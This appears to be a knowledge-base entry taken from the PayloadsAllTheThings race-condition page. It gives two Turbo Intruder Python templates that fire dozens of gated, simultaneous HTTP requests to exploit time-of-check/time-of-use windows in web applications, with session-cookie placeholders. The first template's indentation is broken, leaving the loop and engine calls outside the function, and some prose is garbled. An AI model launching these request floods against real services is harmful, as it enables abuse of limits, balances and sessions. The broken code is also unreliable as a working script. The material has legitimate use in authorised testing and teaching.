---
id: patt-race-condition-turbo-intruder
name: Race Condition — Turbo Intruder
description: 1. Send request to turbo intruder
tags: [web, payloadsallthethings, race-condition, toc, toctou]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Race Condition/README.md
---

## Turbo Intruder

### Example 1

1. Send request to turbo intruder
2. Use this python code as a payload of the turbo intruder

   ```python
   def queueRequests(target, wordlists):
       engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=30,
                           pipeline=False
                           )

   for i in range(30):
       engine.queue(target.req, i)
           engine.queue(target.req, target.baseInput, gate='race1')


       engine.start(timeout=5)
   engine.openGate('race1')

       engine.complete(timeout=60)


   def handleResponse(req, interesting):
       table.add(req)
   ```

3. Now set the external HTTP header x-request: %s - :warning: This is needed by the turbo intruder
4. Click "Attack"

### Example 2

This following template can use when use have to send race condition of request2 immediately after send a request1 when the window may only be a few milliseconds.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=False
                           )
    request1 = '''
POST /target-URI-1 HTTP/1.1
Host: <REDACTED>
Cookie: session=<REDACTED>

parameterName=parameterValue
    '''

    request2 = '''
GET /target-URI-2 HTTP/1.1
Host: <REDACTED>
Cookie: session=<REDACTED>
    '''

    engine.queue(request1, gate='race1')
    for i in range(30):
        engine.queue(request2, gate='race1')
    engine.openGate('race1')
    engine.complete(timeout=60)
def handleResponse(req, interesting):
    table.add(req)
```
